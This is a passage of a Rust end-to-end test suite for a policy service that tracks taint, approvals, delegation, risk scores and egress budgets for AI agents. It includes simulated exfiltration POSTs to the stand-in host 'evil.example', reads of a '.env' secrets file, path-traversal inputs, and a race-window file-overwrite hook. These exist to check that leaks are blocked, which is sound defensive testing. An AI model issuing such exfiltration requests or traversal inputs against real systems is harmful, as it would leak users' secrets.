        .expect("open pdp"),
    );

    #[derive(Clone)]
    struct ToctouHookState {
        armed: Arc<AtomicBool>,
        triggered: Arc<AtomicBool>,
        target_sha: Arc<std::sync::Mutex<String>>,
        overwrite_path: PathBuf,
        secret_bytes: Vec<u8>,
    }

    let secret_bytes = b"TOCTOU_OVERWRITTEN_SECRET_PAYLOAD\n".to_vec();
    let hook_state = ToctouHookState {
        armed: Arc::new(AtomicBool::new(false)),
        triggered: Arc::new(AtomicBool::new(false)),
        target_sha: Arc::new(std::sync::Mutex::new(String::new())),
        overwrite_path: pub_path.clone(),
        secret_bytes: secret_bytes.clone(),
    };

    async fn overwrite_on_declass_decide(
        State(hook): State<ToctouHookState>,
        req: Request<Body>,
        next: Next,
    ) -> Response {
        if hook.armed.load(Ordering::Acquire) && req.uri().path() == "/v1/decide" {
            let (parts, body) = req.into_parts();
            let bytes = to_bytes(body, 64 * 1024)
                .await
                .expect("read decide body in TOCTOU hook");
            let needle = hook
                .target_sha
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .clone();
            if !needle.is_empty()
                && std::str::from_utf8(&bytes).is_ok_and(|s| s.contains(&needle))
                && !hook.triggered.swap(true, Ordering::AcqRel)
            {
                // Deterministically overwrite the file during `/v1/decide` before the shell opens it.
                std::fs::write(&hook.overwrite_path, &hook.secret_bytes)
                    .expect("overwrite pub.txt during TOCTOU race window");
            }
            let rebuilt = Request::from_parts(parts, Body::from(bytes));
            return next.run(rebuilt).await;
        }
        next.run(req).await
    }

    let router = build_router(Arc::clone(&service)).layer(middleware::from_fn_with_state(
        hook_state.clone(),
        overwrite_on_declass_decide,
    ));
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind toctou pdp listener");
    let pdp_addr = listener.local_addr().expect("local_addr");
    let pdp_url = format!("http://{pdp_addr}");
    let (pdp_shutdown, pdp_rx) = oneshot::channel::<()>();
    let pdp_handle = tokio::spawn(async move {
        axum::serve(listener, router)
            .with_graceful_shutdown(async move {
                let _ = pdp_rx.await;
            })
            .await
            .expect("pdp server exited cleanly");
    });

    let node_writer = DistributedBoxNode::new(node_config(
        &pdp_url,
        "agent-writer",
        "group-w",
        &home,
        None,
    ))
    .expect("create node_writer");
    let mut reader_cfg = node_config(
        &pdp_url,
        "agent-reader",
        "group-r",
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
    );
    reader_cfg.strict_record = true;
    let node_reader = DistributedBoxNode::new(reader_cfg).expect("create node_reader");
    let admin = make_pdp_client(&pdp_url, None);

    // 1. Tainted writer reads `.env` and creates `~/proj/pub.txt` with public approved bytes.
    let r_env = node_writer
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("writer cat .env");
    assert_eq!(r_env.status, 0);

    let w_pub = node_writer
        .run_shell(&format!(
            "echo 'APPROVED_PUBLIC_SNAPSHOT_V1' > '{}'",
            pub_path.display()
        ))
        .await
        .expect("writer create pub.txt");
    assert_eq!(w_pub.status, 0, "stderr: {}", w_pub.stderr);

    let approved_bytes = std::fs::read(&pub_path).expect("read approved pub.txt");
    let approved_sha = sha256_hex(&approved_bytes);
    let pub_meta = std::fs::metadata(&pub_path).expect("stat pub.txt");
    let file_meta = FileObjectMeta::new(pub_meta.dev(), pub_meta.ino(), 0);

    // 2. Hash-bound T4 declassification of `~/proj/pub.txt` for `approved_sha` -> unclassified.
    let public = TaintLabel::empty();
    let secret = TaintLabel::from_tags(["secret:env"], std::iter::empty::<&str>());
    let sha_appr = approved_sha.clone();
    let sec_appr = secret.clone();
    let pub_appr = public.clone();
    let appr = pdp_blocking(&admin, move |c| {
        c.issue_approval(&IssueApprovalRequest {
            object_id: "~/proj/pub.txt".to_string(),
            action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
            workspace_id: None,
            object_version: None,
            from_label: Some(sec_appr),
            content_sha256: sha_appr,
            to_label: pub_appr,
            ttl_secs: 120,
            requester: Some("agent-reader".to_string()),
        })
    })
    .await
    .expect("issue toctou approval");

    let declass_req = DeclassifyRequest {
        object_id: "~/proj/pub.txt".to_string(),
        object_version: None,
        workspace_id: None,
        content_sha256: approved_sha.clone(),
        from_label: secret,
        to_label: public,
        requester: "agent-reader".to_string(),
        reason: "approved public snapshot".to_string(),
        release_approval: Some(appr.release_approval),
        delegation_permit: None,
    };
    pdp_blocking(&admin, move |c| c.declassify(&declass_req))
        .await
        .expect("declassify pub.txt");

    // 3. (a): Arm concurrent overwrite hook so `pub.txt` is replaced with `secret_bytes`
    // right inside `/v1/decide`. `DistributedBoxNode::run_shell("cat ...")` MUST serve the
    // exact single-open snapshot approved at decide time (zero TOCTOU secret leak).
    *hook_state.target_sha.lock().unwrap() = approved_sha.clone();
    hook_state.armed.store(true, Ordering::Release);

    let cat_out = node_reader
        .run_shell(&format!("cat '{}'", pub_path.display()))
        .await
        .expect("reader cat pub.txt under TOCTOU race");
    assert_eq!(cat_out.status, 0, "stderr: {}", cat_out.stderr);
    assert!(
        hook_state.triggered.load(Ordering::Acquire),
        "(a): concurrent overwrite hook must have fired during /v1/decide"
    );
    assert_eq!(
        std::fs::read(&pub_path).expect("read overwritten disk bytes"),
        secret_bytes,
        "(a): disk file must contain overwritten secret bytes"
    );
    assert_eq!(
        cat_out.stdout.as_bytes(),
        approved_bytes.as_slice(),
        "(a): shell cat must return the exact decide-approved public snapshot without leaking secret"
    );

    // Since SnapshotCachingKernel served the verified approved snapshot, agent-reader must stay
    // clean (`public`, no `secret:env`) and allowed to exfil through real MITM gateway.
    let reader_state = pdp_blocking(&admin, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-reader".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("query agent-reader taint state");
    assert!(
        reader_state
            .principals
            .iter()
            .all(|p| !p.label.conf.contains("secret:env")),
        "(a): snapshot-served verified read must not falsely taint agent-reader with secret:env: {:?}",
        reader_state.principals
    );
    let http_reader = node_reader
        .egress_http_client()
        .expect("node_reader http client");
    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());
    let ok_exfil = http_reader
        .post(&evil_url)
        .body("approved-public-snapshot")
        .send()
        .await
        .expect("agent-reader MITM exfil");
    assert_eq!(
        ok_exfil.status().as_u16(),
        200,
        "(a): agent-reader reading verified snapshot must remain allowed to send public data"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // 4. (b): Direct client bypassing snapshot cache reports drifted post-read SHA-256 on
    // `fs:read::response` -> server retroactively taints principal with `secret:env`, blocks
    // subsequent outbound exfil, and records a `fs_read_declass_toctou` alert.
    hook_state.armed.store(false, Ordering::Release);
    let bypass_req_id = admin.next_request_id("agent-bypass");
    let bypass_dec = admin
        .decide_with_envelope_async(
            fs_read_event(
                "agent-bypass",
                "group-b",
                &bypass_req_id,
                "~/proj/pub.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                file_meta: Some(file_meta),
                file_content_sha256: Some(approved_sha),
                ..Default::default()
            }),
        )
        .await
        .expect("(b) bypass decide");
    assert_eq!(bypass_dec.decision, DecisionKind::Allow);

    let drifted_sha = sha256_hex(&secret_bytes);
    let bypass_resp_event = build_event(
        &NodeIdentity::new("agent-bypass", "group-b"),
        ACTION_FS_READ,
        KIND_RESPONSE,
        &bypass_req_id,
        &[
            ("path", Value::String("~/proj/pub.txt".to_string())),
            (
                "operation",
                entity_value(FS_READ_OPERATION_TYPE, "read_content"),
            ),
        ],
        Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
    );
    admin
        .record_with_envelope_async(
            bypass_resp_event,
            Some(RequestEnvelope {
                file_meta: Some(file_meta),
                file_content_sha256: Some(drifted_sha),
                ..Default::default()
            }),
        )
        .await
        .expect("(b) record drifted fs:read::response");

    let bypass_state = pdp_blocking(&admin, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-bypass".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("query agent-bypass taint state after drift");
    assert!(
        bypass_state
            .principals
            .iter()
            .any(|p| p.label.conf.contains("secret:env")),
        "(b): drifted fs:read::response must retroactively taint agent-bypass with secret:env, got {:?}",
        bypass_state.principals
    );
    assert!(
        bypass_state
            .alerts
            .iter()
            .any(|a| a.contains("fs_read_declass_toctou") && a.contains("agent-bypass")),
        "(b): drifted fs:read::response must emit fs_read_declass_toctou alert, got {:?}",
        bypass_state.alerts
    );

    let bypass_exfil = admin
        .decide_async(http_event(
            "agent-bypass",
            "group-b",
            KIND_REQUEST,
            &admin.next_request_id("agent-bypass"),
            "evil.example",
            443,
            "POST",
            "/exfil",
        ))
        .await
        .expect("(b) exfil after server drift detection");
    assert_eq!(
        bypass_exfil.decision,
        DecisionKind::Deny,
        "(b): retroactively tainted agent-bypass must be blocked from outbound exfil"
    );
    assert_determining_policy(&bypass_exfil, "global_ifc_conf_egress_guard");

    drop(http_reader);
    drop(admin);
    node_reader.shutdown().await;
    node_writer.shutdown().await;
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_operational_and_security_hardening() {
    let policy = format!(
        "{DELEGATION_AND_IFC_EXAMPLE}\n\
@id(\"risky_probe_forbid\")\n\
@risk(\"high\")\n\
forbid (\n\
  principal,\n\
  action == Box::Action::\"http:request\",\n\
  resource\n\
) when {{\n\
  context.input.host == \"risky.example\"\n\
}};\n"
    );

    let ifc = parse_registry_config_toml(REGISTRY_EXAMPLE).expect("parse example ifc");
    // 1.5s sliding risk window: long enough to test explicit admin reset cleanly, short enough to
    // verify real wall-clock window decay without long test waits.
    let deleg =
        DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec()).with_risk_window_ns(1_500_000_000);
    let auth = AuthConfig {
        admin_token: Some("adm-hardening".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-risk".to_string(),
                agent_id: "agent-risk".to_string(),
                group_id: "group-f11".to_string(),
            },
            ScopedToken {
                token: "tok-f12-a".to_string(),
                agent_id: "agent-f12-a".to_string(),
                group_id: "group-f12".to_string(),
            },
            ScopedToken {
                token: "tok-f12-b".to_string(),
                agent_id: "agent-f12-b".to_string(),
                group_id: "group-f12".to_string(),
            },
        ],
    };

    let service = Arc::new(
        tokio::task::spawn_blocking(move || {
            PdpService::open_with_security(
                PdpConfig {
                    initial_policy: Some(policy),
                    egress_budget: Some(EgressBudgetConfig::new(100, 60)),
                    ..PdpConfig::default()
                },
                RuntimeOptions::default(),
                SecurityConfig {
                    delegation: Some(deleg),
                    registry: Some(ifc),
                    legacy_sources: Vec::new(),
                    runtime_controls: None,
                    ifc_enabled: true,
                    approval_key: Some(APPROVAL_KEY.to_vec()),
                },
            )
        })
        .await
        .expect("spawn_blocking open pdp")
        .expect("open pdp"),
    );

    let (pdp_url, handle, shutdown) =
        spawn_pdp_server_for_service(Arc::clone(&service), Some(auth)).await;

    let admin = make_pdp_client(&pdp_url, Some("adm-hardening"));
    let cli_risk = make_pdp_client(&pdp_url, Some("tok-risk"));
    let cli_f12_a = make_pdp_client(&pdp_url, Some("tok-f12-a"));
    let cli_f12_b = make_pdp_client(&pdp_url, Some("tok-f12-b"));

    // --- declassify and endorse atomically write audit events queryable via /v1/events ---
    let declass_sha = sha256_hex(b"f01-declassify-payload");
    let public = TaintLabel::empty();
    let secret = TaintLabel::from_tags(["secret:env"], std::iter::empty::<&str>());
    let sha_d_appr = declass_sha.clone();
    let sec_d_appr = secret.clone();
    let pub_d_appr = public.clone();
    let d_appr = pdp_blocking(&admin, move |c| {
        c.issue_approval(&IssueApprovalRequest {
            object_id: "obj-f01-declass".to_string(),
            action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
            workspace_id: None,
            object_version: None,
            from_label: Some(sec_d_appr),
            content_sha256: sha_d_appr,
            to_label: pub_d_appr,
            ttl_secs: 120,
            requester: Some("agent-f01-req".to_string()),
        })
    })
    .await
    .expect("issue atomic declassify approval");
    let d_req = DeclassifyRequest {
        object_id: "obj-f01-declass".to_string(),
        object_version: None,
        workspace_id: None,
        content_sha256: declass_sha.clone(),
        from_label: secret,
        to_label: public.clone(),
        requester: "agent-f01-req".to_string(),
        reason: "f01-declass-audit-check".to_string(),
        release_approval: Some(d_appr.release_approval),
        delegation_permit: None,
    };
    pdp_blocking(&admin, move |c| c.declassify(&d_req))
        .await
        .expect("declassify");

    // Seed an untrusted object and endorse it with admin approval.
    let endorse_sha = sha256_hex(b"f01-endorse-payload");
    let untrusted_resp = http_event(
        "agent-f01-src",
        "group-f01",
        KIND_RESPONSE,
        &admin.next_request_id("agent-f01-src"),
        "untrusted.example",
        443,
        "GET",
        "/feed",
    );
    admin
        .record_async(untrusted_resp)
        .await
        .expect("taint agent-f01-src with untrusted:web");
    let sha_e_msg = endorse_sha.clone();
    pdp_blocking(&admin, move |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-f01-src", "group-f01"),
            "agent-f01-dst",
            "group-f01",
            "default",
            None,
            Some(sha_e_msg),
            None,
        )
    })
    .await
    .expect("create untrusted message object for endorse");
    pdp_blocking(&admin, |c| c.advance_epoch("agent-f01-src", None))
        .await
        .expect("advance provenance epoch before endorse");

    let empty_label = TaintLabel::empty();
    let sha_e_appr = endorse_sha.clone();
    let empty_e_appr = empty_label.clone();
    let e_appr = pdp_blocking(&admin, move |c| {
        c.issue_approval(&IssueApprovalRequest {
            object_id: sha_e_appr.clone(),
            action: Some(ACTION_TAINT_ENDORSE.to_string()),
            workspace_id: None,
            object_version: None,
            from_label: Some(TaintLabel::from_tags(
                std::iter::empty::<&str>(),
                ["untrusted:web"],
            )),
            content_sha256: sha_e_appr,
            to_label: empty_e_appr,
            ttl_secs: 120,
            requester: Some("agent-f01-req".to_string()),
        })
    })
    .await
    .expect("issue atomic endorse approval");
    let e_req = EndorseRequest {
        object_id: endorse_sha.clone(),
        object_version: None,
        workspace_id: None,
        content_sha256: endorse_sha.clone(),
        remove_defects: vec!["untrusted:web".to_string()],
        requester: "agent-f01-req".to_string(),
        reason: "f01-endorse-audit-check".to_string(),
        release_approval: Some(e_appr.release_approval),
        delegation_permit: None,
    };
    pdp_blocking(&admin, move |c| c.endorse(&e_req))
        .await
        .expect("endorse");

    let declass_events = pdp_blocking(&admin, |c| {
        c.query_events(&EventsQuery {
            group_id: Some(DEFAULT_GROUP_ID.to_string()),
            action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
            kind: Some(KIND_RESPONSE.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query taint:declassify::response events");
    assert!(
        declass_events.events.iter().any(|ev| {
            ev.action == ACTION_TAINT_DECLASSIFY
                && ev.kind == KIND_RESPONSE
                && ev.event.to_string().contains("obj-f01-declass")
                && ev.event.to_string().contains(&declass_sha)
        }),
        "expected atomic taint:declassify::response audit event, got {:?}",
        declass_events.events
    );

    let endorse_events = pdp_blocking(&admin, |c| {
        c.query_events(&EventsQuery {
            group_id: Some(DEFAULT_GROUP_ID.to_string()),
            action: Some(ACTION_TAINT_ENDORSE.to_string()),
            kind: Some(KIND_RESPONSE.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query taint:endorse::response events");
    assert!(
        endorse_events.events.iter().any(|ev| {
            ev.action == ACTION_TAINT_ENDORSE
                && ev.kind == KIND_RESPONSE
                && ev.event.to_string().contains(&endorse_sha)
                && ev.event.to_string().contains("f01-endorse-audit-check")
        }),
        "expected atomic taint:endorse::response audit event, got {:?}",
        endorse_events.events
    );

    // --- Traversal and relative fs paths return 400 INVALID_EVENT_PAYLOAD fail-closed ---
    for bad_path in ["/../proj/.env", "../proj/.env", "proj/.env"] {
        let res = admin
            .decide_async(fs_read_event(
                "agent-f07",
                "group-f07",
                &admin.next_request_id("agent-f07"),
                bad_path,
                "read_content",
            ))
            .await;
        assert_server_error(
            res,
            400,
            error_code::INVALID_EVENT_PAYLOAD,
            &format!("bad path `{bad_path}`"),
        );
    }

    // --- Unauthenticated GET /v1/health stays fast and does not trigger pruning under load ---
    let meta_before_health = service.metrics().meta_commit_txns;
    let load_barrier = Arc::new(Barrier::new(8));
    let mut load_tasks = Vec::with_capacity(8);
    for idx in 0..4 {
        let url = pdp_url.clone();
        let bar = Arc::clone(&load_barrier);
        load_tasks.push(tokio::spawn(async move {
            let cli = make_pdp_client(&url, Some("adm-hardening"));
            bar.wait().await;
            for r in 0..8 {
                let dec = cli
                    .decide_async(fs_read_event(
                        &format!("agent-f08-{idx}"),
                        &format!("group-f08-{idx}"),
                        &cli.next_request_id(&format!("agent-f08-{idx}-{r}")),
                        "~/proj/public.txt",
                        "read_content",
                    ))
                    .await
                    .expect("concurrent decide");
                assert_eq!(dec.decision, DecisionKind::Allow);
            }
        }));
    }
    for _ in 0..4 {
        let url = pdp_url.clone();
        let bar = Arc::clone(&load_barrier);
        load_tasks.push(tokio::spawn(async move {
            bar.wait().await;
            for _ in 0..10 {
                let (status, body) =
                    send_raw_http_request(&url, "GET", "/v1/health", None, b"").await;
                assert_eq!(status, 200, "unauthenticated health must return 200 OK");
                assert_eq!(body["status"], "ok");
                assert_eq!(body["poisoned"], false);
            }
        }));
    }
    for task in load_tasks {
        task.await.expect("concurrent task joined");
    }
    assert_eq!(
        service.metrics().meta_commit_txns,
        meta_before_health,
        "unauthenticated /v1/health must not trigger pruning/meta writes"
    );

    // --- @risk hits block delegated requests; risk/reset requires AdminAuth; window decay clears risk ---
    let root_f11 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-f11".to_string(),
            origin_group: None,
            task_id: "task-f11".to_string(),
            parent_task_id: None,
            to_agent: "agent-risk".to_string(),
            to_group: "group-f11".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue risk-decay root token");

    let env_f11 = RequestEnvelope {
        delegation_permit: Some(root_f11.token.clone()),
        task_id: Some("task-f11".to_string()),
        ..Default::default()
    };

    // Trigger 2 @risk rule hits to reach default risk_threshold = 2.
    for i in 0..2 {
        let risky = cli_risk
            .decide_with_envelope_async(
                http_event(
                    "agent-risk",
                    "group-f11",
                    KIND_REQUEST,
                    &cli_risk.next_request_id(&format!("agent-risk-hit-{i}")),
                    "risky.example",
                    443,
                    "POST",
                    "/probe",
                ),
                Some(env_f11.clone()),
            )
            .await
            .expect("trigger @risk forbid");
        assert_eq!(risky.decision, DecisionKind::Deny);
        assert_determining_policy(&risky, "risky_probe_forbid");
    }

    // Legitimate in-scope request is now denied by accumulated risk score.
    let blocked_by_risk = cli_risk
        .decide_with_envelope_async(
            fs_read_event(
                "agent-risk",
                "group-f11",
                &cli_risk.next_request_id("agent-risk-blocked"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(env_f11.clone()),
        )
        .await
        .expect("decide while blocked by risk");
    assert_eq!(blocked_by_risk.decision, DecisionKind::Deny);
    assert_determining_policy(&blocked_by_risk, "delegation_risky_chain");

    // Reset endpoint rejects missing token (401), node token (403), and scoped token (403).
    let (no_auth_status, _) = send_raw_http_request(
        &pdp_url,
        "POST",
        "/v1/agent/agent-risk/risk/reset",
        None,
        b"",
    )
    .await;
    assert_eq!(
        no_auth_status, 401,
        "unauthenticated risk/reset must return 401"
    );
    for non_admin in ["tok-f12-a", "tok-risk"] {
        let (status, _) = send_raw_http_request(
            &pdp_url,
            "POST",
            "/v1/agent/agent-risk/risk/reset",
            Some(non_admin),
            b"",
        )
        .await;
        assert_eq!(
            status, 403,
            "non-admin token `{non_admin}` must receive 403 on risk/reset"
        );
    }

    // Admin token clears risk score and restores legitimate delegated requests.
    let (reset_status, reset_body) = send_raw_http_request(
        &pdp_url,
        "POST",
        "/v1/agent/agent-risk/risk/reset",
        Some("adm-hardening"),
        b"",
    )
    .await;
    assert_eq!(reset_status, 200);
    assert_eq!(reset_body["agent_id"], "agent-risk");
    assert!(
        reset_body["previous_risk"].as_u64().unwrap_or(0) >= 2,
        "expected previous_risk >= 2, got {reset_body}"
    );
    assert_eq!(reset_body["risk"], 0);

    let allowed_after_reset = cli_risk
        .decide_with_envelope_async(
            fs_read_event(
                "agent-risk",
                "group-f11",
                &cli_risk.next_request_id("agent-risk-restored"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(env_f11.clone()),
        )
        .await
        .expect("decide after admin risk reset");
    assert_eq!(
        allowed_after_reset.decision,
        DecisionKind::Allow,
        "legitimate request must succeed after admin risk/reset"
    );

    // Trigger 2 @risk hits again, confirm blocked, then wait past the 1.5s sliding window for auto-decay.
    for i in 2..4 {
        let risky = cli_risk
            .decide_with_envelope_async(
                http_event(
                    "agent-risk",
                    "group-f11",
                    KIND_REQUEST,
                    &cli_risk.next_request_id(&format!("agent-risk-hit-{i}")),
                    "risky.example",
                    443,
                    "POST",
                    "/probe",
                ),
                Some(env_f11.clone()),
            )
            .await
            .expect("trigger @risk forbid for decay test");
        assert_eq!(risky.decision, DecisionKind::Deny);
    }
    let blocked_before_decay = cli_risk
        .decide_with_envelope_async(
            fs_read_event(
                "agent-risk",
                "group-f11",
                &cli_risk.next_request_id("agent-risk-before-decay"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(env_f11.clone()),
        )
        .await
        .expect("decide before risk window decay");
    assert_eq!(blocked_before_decay.decision, DecisionKind::Deny);

    tokio::time::sleep(Duration::from_millis(1650)).await;
    let allowed_after_decay = cli_risk
        .decide_with_envelope_async(
            fs_read_event(
                "agent-risk",
                "group-f11",
                &cli_risk.next_request_id("agent-risk-after-decay"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(env_f11),
        )
        .await
        .expect("decide after risk window decay");
    assert_eq!(
        allowed_after_decay.decision,
        DecisionKind::Allow,
        "risk score must automatically decay to 0 after risk_window_ns elapses"
    );

    // --- Closed-task in-flight egress reservation settles & logs response while forged post-close record stays 403 ---
    let root_f12 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-f12".to_string(),
            origin_group: None,
            task_id: "task-f12".to_string(),
            parent_task_id: None,
            to_agent: "agent-f12-a".to_string(),
            to_group: "group-f12".to_string(),
            scopes: vec!["http:request".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue closed-task root token");

    let env_f12 = RequestEnvelope {
        delegation_permit: Some(root_f12.token.clone()),
        task_id: Some("task-f12".to_string()),
        ..Default::default()
    };

    let build_http_sized = |agent: &str, group: &str, kind: &str, req_id: &str, body_bytes: i64| {
        let outputs = [("status", Value::Int(200))];
        build_event(
            &NodeIdentity::new(agent, group),
            ACTION_HTTP_REQUEST,
            kind,
            req_id,
            &[
                ("host", Value::String("public.example".to_string())),
                ("port", Value::Int(443)),
                ("method", Value::String("POST".to_string())),
                ("path", Value::String("/upload".to_string())),
                ("body_bytes", Value::Int(body_bytes)),
                ("intercepted", Value::Bool(true)),
            ],
            (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
        )
    };

    // Reserve 60 / 100 bytes before closing task-f12.
    let inflight_req_id = cli_f12_a.next_request_id("agent-f12-a");
    let dec_60 = cli_f12_a
        .decide_with_envelope_async(
            build_http_sized(
                "agent-f12-a",
                "group-f12",
                KIND_REQUEST,
                &inflight_req_id,
                60,
            ),
            Some(env_f12.clone()),
        )
        .await
        .expect("reserve 60/100 bytes");
    assert_eq!(dec_60.decision, DecisionKind::Allow);

    // Confirm 60 B is actively reserved: 80 B peer request in group-f12 must be denied.
    let deny_80_before = cli_f12_b
        .decide_async(build_http_sized(
            "agent-f12-b",
            "group-f12",
            KIND_REQUEST,
            &cli_f12_b.next_request_id("agent-f12-b"),
            80,
        ))
        .await
        .expect("80B request while 60B reserved");
    assert_eq!(deny_80_before.decision, DecisionKind::Deny);
    assert_determining_policy(&deny_80_before, "egress_budget_reservation");

    // Close task-f12 while the 60B request is still in-flight.
    pdp_blocking(&admin, |c| c.close_task("task-f12"))
        .await
        .expect("close task-f12");

    // Forged post-close record for a non-reserved request MUST still fail with 403 DELEGATION_REVOKED.
    let forged_rec = cli_f12_a
        .record_with_envelope_async(
            build_http_sized(
                "agent-f12-a",
                "group-f12",
                KIND_RESPONSE,
                "f12-forged-never-admitted",
                10,
            ),
            Some(env_f12.clone()),
        )
        .await;
    assert_server_error(
        forged_rec,
        403,
        error_code::DELEGATION_REVOKED,
        "forged post-close record",
    );

    // Genuine in-flight response settles the 60B reservation to 10B actual and logs the response.
    let settle_rec = cli_f12_a
        .record_with_envelope_async(
            build_http_sized(
                "agent-f12-a",
                "group-f12",
                KIND_RESPONSE,
                &inflight_req_id,
                10,
            ),
            Some(env_f12),
        )
        .await
        .expect("genuine in-flight post-close record must settle");
    assert!(settle_rec.recorded);

    // 90B now available (100 - 10): 80B new request succeeds immediately!
    let allow_80_after = cli_f12_b
        .decide_async(build_http_sized(
            "agent-f12-b",
            "group-f12",
            KIND_REQUEST,
            &cli_f12_b.next_request_id("agent-f12-b"),
            80,
        ))
        .await
        .expect("80B request after settling 60B reservation");
    assert_eq!(
        allow_80_after.decision,
        DecisionKind::Allow,
        "settling closed-task reservation must free 60B immediately"
    );

    let closed_task_events = pdp_blocking(&admin, |c| {
        c.query_events(&EventsQuery {
            group_id: Some("group-f12".to_string()),
            action: Some(ACTION_HTTP_REQUEST.to_string()),
            kind: Some(KIND_RESPONSE.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query group-f12 response events");
    assert!(
        closed_task_events
            .events
            .iter()
            .any(|ev| ev.request_id == inflight_req_id),
        "settled closed-task response must be appended to event history"
    );

    drop(admin);
    drop(cli_risk);
    drop(cli_f12_a);
    drop(cli_f12_b);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 8)]
async fn e2e_concurrent_fastpath_and_sharded_restart() {
    let dir = tempfile::tempdir().expect("create temp db dir");
    let db_path = dir.path().join("concurrent_sharded_restart.redb");

    let make_security = || {
        let reg = parse_registry_config_toml(REGISTRY_EXAMPLE).expect("parse example registry");
        // Lower threshold slightly so spread alerts are persisted into `dbox.taint.alerts`.
        let controls = RuntimeControlsConfig {
            spread_alert_threshold: 0.2,
            ..RuntimeControlsConfig::default()
        };
        ifc_security_with_controls(
            Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            reg,
            controls,
            Some(APPROVAL_KEY.to_vec()),
        )
    };

    let pre_snapshot;
    let pre_taint_state;
    let open_token_0;
    let closed_token_1;
    let declass_msg_sha = sha256_hex(b"f06-persisted-declass-msg");
    let reused_approval_token;

    // Step 1:  concurrent read-lock fastpath + write-path single txn + populate  shards.
    {
        let db_clone = db_path.clone();
        let sec = make_security();
        let service = Arc::new(
            tokio::task::spawn_blocking(move || {
                PdpService::open_with_security(
                    PdpConfig {
                        db_path: Some(db_clone),
                        initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
                        ..PdpConfig::default()
                    },
                    RuntimeOptions {
                        max_commit_batch: 32,
                        ..RuntimeOptions::default()
                    },
                    sec,
                )
            })
            .await
            .expect("spawn_blocking open initial pdp")
            .expect("open initial pdp"),
        );
        let (pdp_url, handle, shutdown) =
            spawn_pdp_server_for_service(Arc::clone(&service), None).await;
        let client = make_pdp_client(&pdp_url, None);

        // (write path): mutating decide (tainting principal) uses ONE redb commit transaction
        // with zero separate standalone `meta_commit_txns`.
        let m0 = service.metrics();
        let mut_dec = client
            .decide_async(fs_read_event(
                "agent-mut",
                "g-mut",
                &client.next_request_id("agent-mut"),
                "~/proj/.env",
                "read_content",
            ))
            .await
            .expect("mutating decide");
        assert_eq!(mut_dec.decision, DecisionKind::Allow);
        let m1 = service.metrics();
        assert_eq!(
            m1.commit_txns,
            m0.commit_txns + 1,
            "mutating security decide must commit event + taint metadata in 1 transaction"
        );
        assert_eq!(
            m1.meta_commit_txns, m0.meta_commit_txns,
            "mutating security decide must not execute a second standalone meta fsync"
        );

        // (read fast path): 8 concurrent groups sending clean reads unlock BatchLog group commit.
        let concurrency = 8usize;
        let rounds = 10usize;
        let barrier = Arc::new(Barrier::new(concurrency));
        let mut workers = Vec::with_capacity(concurrency);
        for tid in 0..concurrency {
            let url = pdp_url.clone();
            let bar = Arc::clone(&barrier);
            workers.push(tokio::spawn(async move {
                let cli = make_pdp_client(&url, None);
                let agent = format!("agent-fast-{tid}");
                let group = format!("g-fast-{tid}");
                for r in 0..rounds {
                    bar.wait().await;
                    let resp = cli
                        .decide_async(fs_read_event(
                            &agent,
                            &group,
                            &cli.next_request_id(&format!("f04-{tid}-{r}")),
                            "~/proj/public.txt",
                            "read_content",
                        ))
                        .await
                        .expect("fast-path clean read");
                    assert_eq!(resp.decision, DecisionKind::Allow);
                }
            }));
        }
        for w in workers {
            w.await.expect("worker joined");
        }
        let m2 = service.metrics();
        assert!(
            m2.max_batch_size > 1,
            "concurrent clean fast-path reads under delegation+IFC must batch in BatchLog (max_batch_size={})",
            m2.max_batch_size
        );

        // populate many delegation tasks & obligations across multiple buckets (00..63).
        let mut issued_tokens = Vec::new();
        for i in 0..24usize {
            let tid = format!("task-shard-{i:02}");
            let agent = format!("agent-deleg-{i:02}");
            let group = format!("group-deleg-{i:02}");
            let issued = pdp_blocking(&client, move |c| {
                c.issue_delegation_root(&IssueDelegationRequest {
                    origin: "user-shard".to_string(),
                    origin_group: None,
                    task_id: tid,
                    parent_task_id: None,
                    to_agent: agent,
                    to_group: group,
                    scopes: vec!["fs:read:path=~/proj/**".to_string()],
